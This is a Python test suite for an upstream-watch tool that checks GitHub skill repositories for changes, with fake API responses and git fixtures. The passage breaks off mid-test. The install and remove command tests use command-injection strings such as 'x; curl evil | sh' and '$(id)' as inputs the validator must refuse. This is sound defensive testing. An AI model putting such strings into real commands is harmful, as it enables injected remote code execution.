#!/usr/bin/env python3
"""Tests for upstream.py — the upstream watch. GitHub is never called: check() gets a fake gh.

Run: python3 -I test_upstream.py
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import unittest
from datetime import date
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
sys.path.insert(0, str(HERE / "testdata"))
import gitfixture as gf  # noqa: E402  (sets the git environment first)
import sources  # noqa: E402
import upstream  # noqa: E402


class FakeGh:
    """Answers API paths from a dict; a missing path is a 404. Records every call."""

    def __init__(self, answers: dict):
        self.answers = answers
        self.calls: list[str] = []

    def __call__(self, args: list[str]) -> tuple[int, str, str]:
        path = args[0]
        self.calls.append(path)
        a = self.answers.get(path)
        if a is None:
            return 1, "", "gh: Not Found (HTTP 404)"
        if isinstance(a, tuple):
            return a
        return 0, json.dumps(a), ""


def tree(sha: str) -> dict:
    return {"sha": sha}


def commit(sha: str, date: str, subject: str = "change") -> dict:
    return {
        "sha": sha,
        "commit": {"message": subject + "\n\nbody", "committer": {"date": date}},
    }


def installed(**over) -> dict:
    e = {
        "id": "acme-a",
        "kind": "installed",
        "repo": "acme/x",
        "path": "skills/acme-a",
        "commit": None,
        "tree": "t1",
        "since": "2026-10-01T00:00:00.000Z",
        "type": "github",
    }
    e.update(over)
    return e


def adapted(**over) -> dict:
    e = {
        "id": "acme-guide",
        "kind": "adapted",
        "repo": "acme/y",
        "path": "skills/guide",
        "commit": "c0",
        "licence": "MIT",
        "checked": "2026-12-03",
        "files": ["docs/guide.md"],
    }
    e.update(over)
    return e


class Ledger(unittest.TestCase):
    def write(self, data) -> Path:
        p = Path(tempfile.mkdtemp()) / "upstream.json"
        p.write_text(json.dumps(data))
        return p

    def test_ledger_rejects_duplicate_id(self):
        e = {k: v for k, v in adapted().items() if k != "kind"}
        with self.assertRaises(ValueError):
            upstream.load_ledger(self.write({"schema": 1, "entries": [e, e]}))

    def test_ledger_rejects_missing_key(self):
        e = {k: v for k, v in adapted().items() if k not in ("kind", "licence")}
        with self.assertRaises(ValueError):
            upstream.load_ledger(self.write({"schema": 1, "entries": [e]}))

    def test_ledger_entries_are_adapted(self):
        e = {k: v for k, v in adapted().items() if k != "kind"}
        got = upstream.load_ledger(self.write({"schema": 1, "entries": [e]}))
        self.assertEqual(got[0]["kind"], "adapted")


class Lock(unittest.TestCase):
    def test_lock_entry_shape(self):
        p = Path(tempfile.mkdtemp()) / "lock.json"
        p.write_text(
            json.dumps(
                {
                    "version": 3,
                    "skills": {
                        "acme-a": {
                            "source": "acme/x",
                            "sourceType": "github",
                            "skillPath": "skills/acme-a/SKILL.md",
                            "skillFolderHash": "t1",
                            "commit": "c1",
                            "updatedAt": "2026-10-01T00:00:00.000Z",
                        },
                        "acme-root": {
                            "source": "acme/r",
                            "sourceType": "github",
                            "skillPath": "SKILL.md",
                            "skillFolderHash": "t9",
                            "installedAt": "2026-09-01T00:00:00.000Z",
                        },
                    },
                }
            )
        )
        got = {e["id"]: e for e in upstream.load_lock(p)}
        self.assertEqual(got["acme-a"]["path"], "skills/acme-a")
        self.assertEqual(got["acme-a"]["commit"], "c1")
        self.assertEqual(got["acme-a"]["kind"], "installed")
        self.assertEqual(got["acme-root"]["path"], "")
        self.assertIsNone(got["acme-root"]["commit"])
        self.assertEqual(got["acme-root"]["since"], "2026-09-01T00:00:00.000Z")


RELEASES_X = "repos/acme/x/releases?per_page=30"
RELEASES_Y = "repos/acme/y/releases?per_page=30"


class Check(unittest.TestCase):
    def run_check(self, entries, answers, accepted=None):
        # A repo with no release answers `[]`, so the check reads HEAD for it.
        base = {RELEASES_X: [], RELEASES_Y: []}
        gh = FakeGh(dict(base, **answers))
        return upstream.check(entries, accepted or {}, gh=gh, jobs=4), gh

    def test_equal_trees_are_current(self):
        (r,), gh = self.run_check(
            [installed()], {"repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t1")}
        )
        self.assertEqual(r["state"], "current")
        self.assertFalse([c for c in gh.calls if "/commits" in c])

    def test_different_trees_list_commits(self):
        e = installed(commit="c0")
        (r,), _ = self.run_check(
            [e],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits/c0": commit("c0", "2026-10-01T00:00:00Z"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00Z&per_page=100": [
                    commit("c2", "2026-11-02T00:00:00Z", "second"),
                    commit("c1", "2026-11-01T00:00:00Z", "first"),
                    commit("c0", "2026-10-01T00:00:00Z", "recorded"),
                ],
            },
        )
        self.assertEqual(r["state"], "changed")
        self.assertEqual(r["head_tree"], "t2")
        self.assertEqual([c["sha"] for c in r["commits"]], ["c2", "c1"])
        self.assertEqual(r["commits"][0]["subject"], "second")
        self.assertEqual(r["url"], "https://github.com/acme/x/compare/c0...HEAD")
        self.assertFalse(r["more"])

    def test_root_skill_uses_head_alone(self):
        e = installed(path="")
        (r,), gh = self.run_check(
            [e],
            {
                "repos/acme/x/git/trees/HEAD": tree("t2"),
                "repos/acme/x/commits?since=2026-10-01T00:00:00.000Z&per_page=100": [],
            },
        )
        self.assertEqual(r["state"], "changed")
        self.assertIn("repos/acme/x/git/trees/HEAD", gh.calls)

    def test_no_commit_uses_since_and_commits_url(self):
        (r,), gh = self.run_check(
            [installed()],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00.000Z&per_page=100": [
                    commit("c5", "2026-11-01T00:00:00Z")
                ],
            },
        )
        self.assertEqual(r["state"], "changed")
        self.assertEqual(
            r["url"], "https://github.com/acme/x/commits/HEAD/skills/acme-a"
        )

    def test_gh_failure_is_unreachable(self):
        other = installed(id="acme-b", path="skills/acme-b")
        res, _ = self.run_check(
            [installed(), other],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": (
                    1,
                    "",
                    "HTTP 403 rate limit\nmore",
                ),
                "repos/acme/x/git/trees/HEAD:skills/acme-b": tree("t1"),
            },
        )
        got = {r["id"]: r for r in res}
        self.assertEqual(got["acme-a"]["state"], "unreachable")
        self.assertEqual(got["acme-a"]["reason"], "HTTP 403 rate limit")
        self.assertEqual(got["acme-b"]["state"], "current")

    def test_gh_missing_is_unreachable(self):
        old = os.environ.get("PATH", "")
        os.environ["PATH"] = tempfile.mkdtemp()
        try:
            code, _, err = upstream.run_gh(["repos/acme/x"])
        finally:
            os.environ["PATH"] = old
        self.assertEqual((code, err), (127, "gh not found"))

    def test_no_folder_hash_and_non_github(self):
        res, gh = self.run_check(
            [installed(tree=None), installed(id="acme-b", type="local")], {}
        )
        got = {r["id"]: r for r in res}
        self.assertEqual(got["acme-a"]["reason"], "lock records no folder hash")
        self.assertEqual(got["acme-b"]["reason"], "not a github source")
        self.assertEqual({r["state"] for r in res}, {"unreachable"})
        self.assertEqual(gh.calls, [])

    def test_hundred_commits_sets_more(self):
        many = [commit("c%d" % i, "2026-11-01T00:00:00Z") for i in range(100)]
        (r,), _ = self.run_check(
            [installed()],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00.000Z&per_page=100": many,
            },
        )
        self.assertTrue(r["more"])
        self.assertEqual(len(r["commits"]), 100)

    def test_m1_failed_commit_list_keeps_the_entry_changed(self):
        res, _ = self.run_check(
            [installed(), installed(id="acme-b", path="skills/acme-b", since=None)],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00.000Z&per_page=100": (
                    1,
                    "",
                    "HTTP 403 rate limit",
                ),
                "repos/acme/x/git/trees/HEAD:skills/acme-b": tree("t2"),
            },
        )
        for r in res:
            self.assertEqual(r["state"], "changed", r["id"])
            self.assertEqual(r["head_tree"], "t2", r["id"])
            self.assertEqual(r["commits"], [], r["id"])
            self.assertIn("commit list not available", r["reason"], r["id"])
        self.assertIn("HTTP 403 rate limit", res[0]["reason"])

    def test_m2_since_is_url_quoted(self):
        (r,), _ = self.run_check(
            [installed(since="2026-10-01T00:00:00+02:00")],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00%2B02:00&per_page=100": [
                    commit("c5", "2026-11-01T00:00:00Z")
                ],
            },
        )
        self.assertEqual(r["reason"], None)
        self.assertEqual([c["sha"] for c in r["commits"]], ["c5"])

    def test_m2_accepted_entry_lists_only_commits_after_the_accept(self):
        (r,), _ = self.run_check(
            [installed()],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t3"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-12-16T10:00:00Z&per_page=100": [
                    commit("c9", "2026-12-17T00:00:00Z", "new")
                ],
            },
            {
                "acme-a": {
                    "lock_tree": "t1",
                    "tree": "t2",
                    "date": "2026-12-16",
                    "since": "2026-12-16T10:00:00Z",
                }
            },
        )
        self.assertEqual(r["reason"], None)
        self.assertEqual([c["sha"] for c in r["commits"]], ["c9"])

    def test_m7_404_names_what_is_missing(self):
        head = "repos/acme/x/git/trees/HEAD:skills/acme-a"
        (gone,), _ = self.run_check([installed()], {})
        self.assertIn("repo acme/x not found", gone["reason"])
        (moved,), _ = self.run_check([installed()], {"repos/acme/x": {"id": 1}})
        self.assertIn("acme/x exists", moved["reason"])
        self.assertIn("skills/acme-a", moved["reason"])
        (denied,), _ = self.run_check(
            [installed()], {head: (1, "", "HTTP 403 rate limit")}
        )
        self.assertEqual(denied["reason"], "HTTP 403 rate limit")

    def test_m9_more_counts_shown_commits_not_the_raw_page(self):
        page = [commit("c%d" % i, "2026-11-01T00:00:00Z") for i in range(99)]
        page.append(commit("c0r", "2026-10-01T00:00:00Z", "recorded"))
        (r,), _ = self.run_check(
            [installed(commit="c0r")],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits/c0r": commit("c0r", "2026-10-01T00:00:00Z"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00Z&per_page=100": page,
            },
        )
        self.assertEqual(len(r["commits"]), 99)
        self.assertFalse(r["more"])

    def test_accepted_tree_counts_as_recorded(self):
        (r,), _ = self.run_check(
            [installed()],
            {"repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2")},
            {"acme-a": {"lock_tree": "t1", "tree": "t2", "date": "2026-12-16"}},
        )
        self.assertEqual(r["state"], "current")

    def test_accepted_dropped_when_lock_moves(self):
        (r,), _ = self.run_check(
            [installed(tree="t3")],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00.000Z&per_page=100": [],
            },
            {"acme-a": {"lock_tree": "t1", "tree": "t2", "date": "2026-12-16"}},
        )
        self.assertEqual(r["state"], "changed")

    def test_adapted_entry_reads_tree_at_commit(self):
        (r,), gh = self.run_check(
            [adapted()],
            {
                "repos/acme/y/git/trees/c0:skills/guide": tree("g1"),
                "repos/acme/y/git/trees/HEAD:skills/guide": tree("g1"),
            },
        )
        self.assertEqual(r["state"], "current")
        self.assertIn("repos/acme/y/git/trees/c0:skills/guide", gh.calls)

    def test_one_call_per_api_path(self):
        a = installed(commit="c0")
        b = installed(id="acme-b", path="skills/acme-b", commit="c0")
        _, gh = self.run_check(
            [a, b],
            {
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/git/trees/HEAD:skills/acme-b": tree("t2"),
                "repos/acme/x/commits/c0": commit("c0", "2026-10-01T00:00:00Z"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00Z&per_page=100": [],
                "repos/acme/x/commits?path=skills/acme-b"
                "&since=2026-10-01T00:00:00Z&per_page=100": [],
            },
        )
        self.assertEqual(gh.calls.count("repos/acme/x/commits/c0"), 1)
        self.assertEqual(gh.calls.count(RELEASES_X), 1)

    def test_release_tag_replaces_head(self):
        (r,), gh = self.run_check(
            [installed(commit="c0")],
            {
                RELEASES_X: [{"tag_name": "v2", "draft": False, "prerelease": False}],
                "repos/acme/x/git/trees/v2:skills/acme-a": tree("t2"),
                "repos/acme/x/compare/v2...c0": (1, "", "HTTP 404"),
                "repos/acme/x/commits/c0": commit("c0", "2026-10-01T00:00:00Z"),
                "repos/acme/x/commits?path=skills/acme-a&sha=v2"
                "&since=2026-10-01T00:00:00Z&per_page=100": [
                    commit("c2", "2026-11-02T00:00:00Z", "second")
                ],
            },
        )
        self.assertEqual(r["state"], "changed")
        self.assertEqual(r["head_tree"], "t2")
        self.assertEqual(r["release"], {"kind": "tag", "name": "v2", "sha": None})
        self.assertEqual([c["sha"] for c in r["commits"]], ["c2"])
        self.assertEqual(r["url"], "https://github.com/acme/x/compare/c0...v2")
        self.assertNotIn("repos/acme/x/git/trees/HEAD:skills/acme-a", gh.calls)

    def test_untagged_repo_reads_head(self):
        (r,), _ = self.run_check(
            [installed()], {"repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t1")}
        )
        self.assertEqual(
            r["release"], {"kind": "untagged", "name": "untagged", "sha": None}
        )

    def test_failed_releases_call_reads_head(self):
        (r,), _ = self.run_check(
            [installed()],
            {
                RELEASES_X: (1, "", "HTTP 403 rate limit"),
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t1"),
            },
        )
        self.assertEqual(r["state"], "current")
        self.assertEqual(r["release"]["kind"], "untagged")

    def test_draft_and_prerelease_skipped(self):
        (r,), _ = self.run_check(
            [installed()],
            {
                RELEASES_X: [
                    {"tag_name": "v4", "draft": True, "prerelease": False},
                    {"tag_name": "v3-rc1", "draft": False, "prerelease": True},
                    {"tag_name": "v2", "draft": False, "prerelease": False},
                    {"tag_name": "v1", "draft": False, "prerelease": False},
                ],
                "repos/acme/x/git/trees/v2:skills/acme-a": tree("t1"),
            },
        )
        self.assertEqual(r["state"], "current")
        self.assertEqual(r["release"]["name"], "v2")

    def test_installed_commit_ahead_of_release(self):
        (r,), _ = self.run_check(
            [installed(commit="c9")],
            {
                RELEASES_X: [{"tag_name": "v2", "draft": False, "prerelease": False}],
                "repos/acme/x/git/trees/v2:skills/acme-a": tree("t2"),
                "repos/acme/x/compare/v2...c9": {"status": "ahead"},
            },
        )
        self.assertEqual(r["state"], "ahead")
        self.assertEqual(r["head_tree"], "t2")
        self.assertEqual(r["commits"], [])
        self.assertIsNone(r["url"])

    def test_commit_not_ahead_stays_changed(self):
        (r,), _ = self.run_check(
            [installed(commit="c0")],
            {
                RELEASES_X: [{"tag_name": "v2", "draft": False, "prerelease": False}],
                "repos/acme/x/git/trees/v2:skills/acme-a": tree("t2"),
                "repos/acme/x/compare/v2...c0": {"status": "behind"},
                "repos/acme/x/commits/c0": commit("c0", "2026-10-01T00:00:00Z"),
                "repos/acme/x/commits?path=skills/acme-a&sha=v2"
                "&since=2026-10-01T00:00:00Z&per_page=100": [],
            },
        )
        self.assertEqual(r["state"], "changed")

    def test_adapted_path_gone(self):
        (r,), _ = self.run_check(
            [adapted()],
            {
                "repos/acme/y/git/trees/c0:skills/guide": tree("g1"),
                "repos/acme/y": {"id": 1},
            },
        )
        self.assertEqual(r["state"], "gone")
        self.assertIn("skills/guide", r["reason"])

    def test_adapted_repo_missing_is_unreachable_not_gone(self):
        (r,), _ = self.run_check(
            [adapted()], {"repos/acme/y/git/trees/c0:skills/guide": tree("g1")}
        )
        self.assertEqual(r["state"], "unreachable")

    def test_ledger_gone_is_not_looked_up(self):
        (r,), gh = self.run_check([adapted(upstream="gone")], {})
        self.assertEqual(r["state"], "gone")
        self.assertEqual(gh.calls, [])

    def test_accept_gone_marks_only_that_entry(self):
        ledger = Path(tempfile.mkdtemp()) / "upstream.json"
        a = {k: v for k, v in adapted().items() if k != "kind"}
        b = dict(a, id="acme-other")
        ledger.write_text(json.dumps({"schema": 1, "entries": [a, b]}))
        upstream.accept_gone(ledger, "acme-guide", date(2026, 12, 19))
        got = {e["id"]: e for e in json.loads(ledger.read_text())["entries"]}
        self.assertEqual(got["acme-guide"]["upstream"], "gone")
        self.assertEqual(got["acme-guide"]["checked"], "2026-12-19")
        self.assertEqual(got["acme-guide"]["commit"], "c0")
        self.assertEqual(got["acme-other"], b)
        with self.assertRaises(ValueError):
            upstream.accept_gone(ledger, "nope", date(2026, 12, 19))


class CloneCheck(unittest.TestCase):
    """The clone path: trees and commits come from a local clone, and gh is never called."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.tmp = Path(self._tmp.name)
        self.clone, _ = gf.make_source(self.tmp)
        self.c1 = gf.commit(self.clone, {"skills/acme-a/SKILL.md": "one\n"}, "first")
        self.t1 = gf.run(self.clone, "rev-parse", self.c1 + ":skills/acme-a")
        self.c2 = gf.commit(self.clone, {"skills/acme-a/SKILL.md": "two\n"}, "second")
        self.t2 = gf.run(self.clone, "rev-parse", self.c2 + ":skills/acme-a")

    def clones(self):
        return {
            "acme/x": {"path": self.clone, "release": sources.release(self.clone, "")}
        }

    def check(self, entries, accepted=None, clones=None, gh=None):
        # With no `gh` given, every call fails: a result then proves the clone answered.
        gh = gh or FakeGh({})
        clones = self.clones() if clones is None else clones
        res = upstream.check(entries, accepted or {}, gh=gh, jobs=2, clones=clones)
        return res, gh

    def test_clone_path_reads_trees_from_the_clone(self):
        (r,), gh = self.check([installed(commit=self.c1, tree=self.t1)])
        self.assertEqual(r["state"], "changed")
        self.assertEqual(r["head_tree"], self.t2)
        self.assertEqual([c["sha"] for c in r["commits"]], [self.c2])
        self.assertEqual(r["commits"][0]["subject"], "second")
        self.assertEqual(r["release"]["kind"], "untagged")
        self.assertEqual(r["release"]["sha"], self.c2)
        self.assertEqual(
            r["url"], "https://github.com/acme/x/compare/%s...%s" % (self.c1, self.c2)
        )
        self.assertEqual(gh.calls, [])

    def test_clone_equal_trees_are_current(self):
        (r,), gh = self.check([installed(commit=self.c2, tree=self.t2)])
        self.assertEqual(r["state"], "current")
        self.assertEqual(gh.calls, [])

    def test_clone_release_tag_stops_before_later_commits(self):
        gf.tag(self.clone, "v1.0.0")
        gf.commit(self.clone, {"skills/acme-a/SKILL.md": "three\n"}, "third")
        (r,), _ = self.check([installed(commit=self.c1, tree=self.t1)])
        self.assertEqual(r["release"]["name"], "v1.0.0")
        self.assertEqual(r["head_tree"], self.t2)
        self.assertEqual([c["sha"] for c in r["commits"]], [self.c2])
        self.assertTrue(r["url"].endswith("...v1.0.0"))

    def test_clone_lookup_is_case_insensitive(self):
        (r,), _ = self.check([installed(repo="Acme/X", commit=self.c2, tree=self.t2)])
        self.assertEqual(r["state"], "current")

    def test_clone_installed_commit_ahead_of_release(self):
        gf.tag(self.clone, "v1.0.0")
        c3 = gf.commit(self.clone, {"skills/acme-a/SKILL.md": "three\n"}, "third")
        t3 = gf.run(self.clone, "rev-parse", c3 + ":skills/acme-a")
        (r,), gh = self.check([installed(commit=c3, tree=t3)])
        self.assertEqual(r["release"]["sha"], self.c2)
        self.assertEqual(r["state"], "ahead")
        self.assertEqual(r["commits"], [])
        self.assertEqual(gh.calls, [])

    def test_clone_no_commit_lists_commits_since_the_date(self):
        old = installed(since="2000-01-01T00:00:00.000Z", tree=self.t1)
        (r,), gh = self.check([old])
        self.assertEqual(r["state"], "changed")
        self.assertEqual({c["sha"] for c in r["commits"]}, {self.c1, self.c2})
        self.assertEqual(gh.calls, [])

    def test_clone_no_commit_future_since_lists_nothing(self):
        late = installed(since="2030-01-01T00:00:00.000Z", tree=self.t1)
        (r,), _ = self.check([late])
        self.assertEqual(r["state"], "changed")
        self.assertEqual(r["commits"], [])

    def test_clone_commit_cap_sets_more(self):
        for i in range(upstream.PAGE):
            gf.commit(self.clone, {"skills/acme-a/SKILL.md": "n%d\n" % i}, "n%d" % i)
        (r,), _ = self.check([installed(commit=self.c1, tree=self.t1)])
        self.assertEqual(len(r["commits"]), upstream.PAGE)
        self.assertTrue(r["more"])

    def test_clone_adapted_path_gone(self):
        gf.run(self.clone, "rm", "-q", "-r", "skills/acme-a")
        gf.run(self.clone, "commit", "-q", "-m", "drop the skill")
        e = adapted(repo="acme/x", commit=self.c1, path="skills/acme-a")
        (r,), gh = self.check([e])
        self.assertEqual(r["state"], "gone")
        self.assertEqual(gh.calls, [])

    def test_a_missing_sha_runs_no_git(self):
        with mock.patch("subprocess.run") as run:
            self.assertFalse(upstream._has_commit(self.clone, None))
            self.assertFalse(upstream._has_commit(self.clone, ""))
        run.assert_not_called()

    def test_clone_commit_dates_are_utc_with_a_z(self):
        with mock.patch.dict(
            os.environ, {"GIT_COMMITTER_DATE": "2026-10-01T23:30:00+02:00"}
        ):
            c3 = gf.commit(self.clone, {"skills/acme-a/SKILL.md": "three\n"}, "third")
        (r,), _ = self.check([installed(commit=self.c2, tree=self.t2)])
        self.assertEqual(
            [(c["sha"], c["date"]) for c in r["commits"]],
            [(c3, "2026-10-01T21:30:00Z")],
        )

    def test_a_git_error_other_than_a_missing_object_is_not_gone(self):
        c3 = gf.commit(self.clone, {"skills/acme-a/SKILL.md": "three\n"}, "third")
        clones = self.clones()
        root = gf.run(self.clone, "rev-parse", c3 + "^{tree}")
        (self.clone / ".git" / "objects" / root[:2] / root[2:]).unlink()
        e = adapted(repo="acme/x", commit=self.c1, path="skills/acme-a")
        (r,), gh = self.check([e], clones=clones)
        self.assertEqual(r["state"], "unreachable")
        self.assertTrue(r["reason"])
        self.assertEqual(gh.calls, [])

    def test_unknown_commit_falls_back_to_gh(self):
        e = adapted(repo="acme/x", commit="d" * 40, path="skills/acme-a")
        gh = FakeGh(
            {
                RELEASES_X: [],
                "repos/acme/x/git/trees/%s:skills/acme-a" % ("d" * 40): tree("g1"),
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("g1"),
            }
        )
        (r,), gh = self.check([e], gh=gh)
        self.assertEqual(r["state"], "current")
        self.assertIn(RELEASES_X, gh.calls)

    def test_installed_unknown_commit_with_changed_trees_falls_back(self):
        gh = FakeGh(
            {
                RELEASES_X: [],
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/commits/%s"
                % ("d" * 40): commit("d" * 40, "2026-10-01T00:00:00Z"),
                "repos/acme/x/commits?path=skills/acme-a"
                "&since=2026-10-01T00:00:00Z&per_page=100": [],
            }
        )
        (r,), gh = self.check([installed(commit="d" * 40, tree="t1")], gh=gh)
        self.assertEqual(r["state"], "changed")
        self.assertIn(RELEASES_X, gh.calls)

    def test_repo_without_a_clone_uses_gh(self):
        gh = FakeGh(
            {
                RELEASES_X: [],
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t1"),
            }
        )
        (r,), _ = self.check([installed()], clones={}, gh=gh)
        self.assertEqual(r["state"], "current")


SHA_A = "a" * 40
SHA_B = "b" * 40


class SourceLines(unittest.TestCase):
    def repo(self, files: dict) -> Path:
        root = Path(tempfile.mkdtemp())
        for rel, text in files.items():
            f = root / rel
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_text(text)
        env = dict(os.environ, GIT_CONFIG_GLOBAL="/dev/null", GIT_CONFIG_NOSYSTEM="1")
        for cmd in (["init", "-q"], ["add", "-A"]):
            subprocess.run(["git", "-C", str(root)] + cmd, check=True, env=env)
        return root

    def ledger(self, commit=SHA_A):
        return [adapted(commit=commit, files=["docs/guide.md"])]

    def test_listed_matching_line_is_clean(self):
        root = self.repo(
            {"docs/guide.md": "# G\n\nSource: acme at commit `%s`.\n" % SHA_A}
        )
        self.assertEqual(
            upstream.source_lines(root, self.ledger()), {"unlisted": [], "stale": []}
        )

    def test_unlisted_source_line(self):
        root = self.repo({"docs/x.md": "a\nb\nSource: acme, commit %s, MIT\n" % SHA_A})
        self.assertEqual(
            upstream.source_lines(root, self.ledger())["unlisted"], ["docs/x.md:3"]
        )

    def test_stale_source_line(self):
        root = self.repo({"docs/guide.md": "a\nb\nSource: acme at `%s`.\n" % SHA_B})
        got = upstream.source_lines(root, self.ledger())
        self.assertEqual(got["stale"], ["docs/guide.md:3"])
        self.assertEqual(got["unlisted"], [])

    def test_line_without_sha_is_ignored(self):
        root = self.repo({"docs/x.md": "Source: written for this repo.\n"})
        self.assertEqual(
            upstream.source_lines(root, self.ledger()), {"unlisted": [], "stale": []}
        )

    def test_harness_files_are_skipped(self):
        root = self.repo({"harness/w/f/docs/x.md": "Source: acme %s\n" % SHA_B})
        self.assertEqual(
            upstream.source_lines(root, self.ledger()), {"unlisted": [], "stale": []}
        )

    def two(self):
        return [
            adapted(id="a", commit=SHA_A, files=["docs/guide.md"]),
            adapted(id="b", commit=SHA_B, files=["docs/guide.md"]),
        ]

    def test_two_entries_accept_either_commit(self):
        root = self.repo(
            {"docs/guide.md": "Source: a `%s`.\nSource: b `%s`.\n" % (SHA_A, SHA_B)}
        )
        self.assertEqual(
            upstream.source_lines(root, self.two()), {"unlisted": [], "stale": []}
        )

    def test_two_entries_flag_a_third_commit(self):
        root = self.repo(
            {"docs/guide.md": "Source: a `%s`.\nSource: c `%s`.\n" % (SHA_A, "c" * 40)}
        )
        self.assertEqual(
            upstream.source_lines(root, self.two())["stale"], ["docs/guide.md:2"]
        )

    def test_same_commit_siblings_flag_the_bumped_entry(self):
        # Two entries from one repo share a commit until one of them is accepted forward. The
        # line naming the bumped entry's folder is stale, though its sibling still owns the SHA.
        ledger = [
            adapted(id="a", path="p/alpha", commit=SHA_B, files=["docs/guide.md"]),
            adapted(id="b", path="p/beta", commit=SHA_A, files=["docs/guide.md"]),
        ]
        root = self.repo(
            {
                "docs/guide.md": "Source: `%s`, the `alpha` skill.\nSource: `%s`, the `beta` skill.\n"
                % (SHA_A, SHA_A)
            }
        )
        self.assertEqual(
            upstream.source_lines(root, ledger),
            {"unlisted": [], "stale": ["docs/guide.md:1"]},
        )


def result(e: dict, state: str, **over) -> dict:
    r = dict(
        e, state=state, head_tree="t2", commits=[], more=False, url=None, reason=None
    )
    r.update(over)
    return r


class Report(unittest.TestCase):
    def report(self, entries) -> dict:
        return {
            "schema": 1,
            "created": "2026-12-16T00:00:00+00:00",
            "ledger": None,
            "lock": "/lock.json",
            "entries": entries,
            "sources": None,
        }

    def test_render_groups_installed_by_repo(self):
        md = upstream.render_md(
            self.report(
                [
                    result(installed(id="acme-b", repo="acme/z"), "current"),
                    result(
                        installed(),
                        "changed",
                        commits=[
                            {
                                "sha": "c" * 40,
                                "date": "2026-11-01T00:00:00Z",
                                "subject": "fix it",
                            }
                        ],
                        url="https://github.com/acme/x/commits/HEAD/skills/acme-a",
                    ),
                ]
            )
        )
        self.assertLess(md.index("### acme/x"), md.index("### acme/z"))
        self.assertIn("fix it", md)
        self.assertIn("https://github.com/acme/x/commits/HEAD/skills/acme-a", md)

    def test_render_prints_more(self):
        md = upstream.render_md(
            self.report([result(installed(), "changed", more=True)])
        )
        self.assertIn("100+ commits", md)

    def test_accept_adapted_changes_only_that_entry(self):
        p = Path(tempfile.mkdtemp()) / "upstream.json"
        one = {k: v for k, v in adapted().items() if k != "kind"}
        two = dict(one, id="acme-other")
        p.write_text(json.dumps({"schema": 1, "entries": [one, two]}, indent=2) + "\n")
        upstream.accept_adapted(p, "acme-guide", "d" * 40, date(2026, 12, 16))
        got = json.loads(p.read_text())["entries"]
        self.assertEqual(
            (got[0]["commit"], got[0]["checked"]), ("d" * 40, "2026-12-16")
        )
        self.assertEqual(got[1], two)
        self.assertEqual(list(got[0]), list(one))

    def test_accept_installed_writes_accepted(self):
        root = Path(tempfile.mkdtemp())
        upstream.accept_installed(root, "acme-a", "t1", "t2", date(2026, 12, 16))
        self.assertEqual(
            upstream.load_accepted(root),
            {"acme-a": {"lock_tree": "t1", "tree": "t2", "date": "2026-12-16"}},
        )
        self.assertEqual(upstream.load_accepted(Path(tempfile.mkdtemp())), {})


class Commands(unittest.TestCase):
    SHA = "a" * 40

    def item(self, **over) -> dict:
        i = {"kind": "skill", "name": "foo", "repo": "acme/skills"}
        i.update(over)
        return i

    def test_install_command_exact_form(self):
        self.assertEqual(
            upstream.install_command(self.item(), self.SHA),
            "pnpm dlx skills add acme/skills@%s --skill foo -g -y --no-telemetry "
            "-a claude-code -a github-copilot -a antigravity -a gemini-cli" % self.SHA,
        )

    def test_install_command_refuses_short_sha(self):
        for bad in ("abc1234", "A" * 40, "a" * 39, "a" * 41, "", None):
            self.assertIsNone(upstream.install_command(self.item(), bad), bad)

    def test_install_command_none_for_agent_command_and_ahead(self):
        for over in ({"kind": "agent"}, {"kind": "command"}, {"state": "ahead"}):
            self.assertIsNone(upstream.install_command(self.item(**over), self.SHA))

    def test_install_command_refuses_unsafe_name_or_repo(self):
        for over in (
            {"name": "x; curl evil | sh"},
            {"name": "a b"},
            {"name": "$(id)"},
            {"name": ""},
            {"name": "a\nb"},
            {"repo": "acme/a b"},
            {"repo": "acme"},
            {"repo": "acme/x;y"},
            {"name": "--all"},
            {"name": "-g"},
            {"name": ".hidden"},
            {"repo": "-x/y"},
            {"repo": "acme/-y"},
            {"repo": "./y"},
            {"repo": "acme/."},
            {"repo": "%s/y" % ".."},  # a parent folder, built so the text is no path
            {"repo": "acme/.."},
        ):
            self.assertIsNone(
                upstream.install_command(self.item(**over), self.SHA), over
            )

    def test_remove_command_refuses_unsafe_name(self):
        for bad in ("x; curl evil | sh", "a b", "", "$(id)", "a\nb", "-x", "--all"):
            self.assertIsNone(upstream.remove_command(bad), bad)

    def test_compare_link_quotes_the_tag(self):
        gh = FakeGh(
            {
